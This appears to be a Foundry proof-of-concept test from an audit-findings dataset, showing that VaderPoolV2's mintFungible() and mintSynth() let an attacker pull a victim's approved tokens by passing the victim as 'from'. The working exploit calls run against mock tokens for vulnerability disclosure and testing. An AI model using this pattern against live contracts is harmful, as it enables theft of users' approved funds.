// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-11-vader__H21
// Bug: VaderPoolV2.mintFungible() and mintSynth() accept an arbitrary `from` address without checking msg.sender == from.
// Test shows: an attacker can call mintFungible() and mintSynth() with `from = victim` and `to = attacker` to drain victim's approved tokens and mint LP/synth tokens to attacker.

pragma solidity =0.8.9;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2021-11-vader/H21_VaderPoolV2/VaderPoolV2.sol";

contract PocERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        require(allowance[from][msg.sender] >= amount, "allow");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract PocLPWrapper {
    mapping(IERC20 => IERC20Extended) public tokens;

    function setToken(IERC20 foreignAsset, IERC20Extended lp) external {
        tokens[foreignAsset] = lp;
    }
}

contract PocSynthFactory {
    mapping(IERC20 => ISynth) public synths;

    function setSynth(IERC20 foreignAsset, ISynth synth) external {
        synths[foreignAsset] = synth;
    }

    function createSynth(IERC20Extended foreignAsset) external returns (ISynth) {
        return synths[IERC20(address(foreignAsset))];
    }
}

contract VaderPoolV2_poc is Test {
    VaderPoolV2 pool;
    PocERC20 nativeAsset;
    PocERC20 foreignAsset;
    PocERC20 lpToken;
    PocERC20 synthToken;
    PocLPWrapper lpWrapper;
    PocSynthFactory synthFactory;

    address victim = address(0x1111);
    address attacker = address(0xBEEF);

    function setUp() public {
        nativeAsset = new PocERC20();
        foreignAsset = new PocERC20();
        lpToken = new PocERC20();
        synthToken = new PocERC20();
        lpWrapper = new PocLPWrapper();
        synthFactory = new PocSynthFactory();

        lpWrapper.setToken(IERC20(address(foreignAsset)), IERC20Extended(address(lpToken)));
        synthFactory.setSynth(IERC20(address(foreignAsset)), ISynth(address(synthToken)));

        pool = new VaderPoolV2(false, IERC20(address(nativeAsset)));
        pool.initialize(
            ILPWrapper(address(lpWrapper)),
            ISynthFactory(address(synthFactory)),
            address(0x2222)
        );
        pool.setTokenSupport(IERC20(address(foreignAsset)), true);
    }

    function test_mintFungible_stealApprovedFunds() public {
        uint256 depositAmt = 100e18;
        nativeAsset.mint(victim, depositAmt);
        foreignAsset.mint(victim, depositAmt);

        vm.startPrank(victim);
        nativeAsset.approve(address(pool), type(uint256).max);
        foreignAsset.approve(address(pool), type(uint256).max);
        vm.stopPrank();

        assertEq(lpToken.balanceOf(attacker), 0);

        vm.prank(attacker);
        uint256 liquidity = pool.mintFungible(
            IERC20(address(foreignAsset)),
            depositAmt,
            depositAmt,
            victim,
            attacker
        );

        assertGt(liquidity, 0);
        assertEq(nativeAsset.balanceOf(victim), 0);
        assertEq(foreignAsset.balanceOf(victim), 0);
        assertEq(lpToken.balanceOf(attacker), liquidity);
    }

    function test_mintSynth_stealApprovedFunds() public {
        // Seed initial pool reserves
        nativeAsset.mint(address(this), 1000e18);
        foreignAsset.mint(address(this), 1000e18);
        nativeAsset.approve(address(pool), type(uint256).max);
        foreignAsset.approve(address(pool), type(uint256).max);
        pool.mintFungible(IERC20(address(foreignAsset)), 1000e18, 1000e18, address(this), address(this));

        // Victim approves pool
        uint256 stealAmt = 100e18;
        nativeAsset.mint(victim, stealAmt);
        vm.prank(victim);
        nativeAsset.approve(address(pool), type(uint256).max);

        assertEq(synthToken.balanceOf(attacker), 0);

        vm.prank(attacker);
        uint256 amountSynth = pool.mintSynth(
            IERC20(address(foreignAsset)),
            stealAmt,
            victim,
            attacker
        );

        assertGt(amountSynth, 0);
        assertEq(nativeAsset.balanceOf(victim), 0);
        assertEq(synthToken.balanceOf(attacker), amountSynth);
    }
}
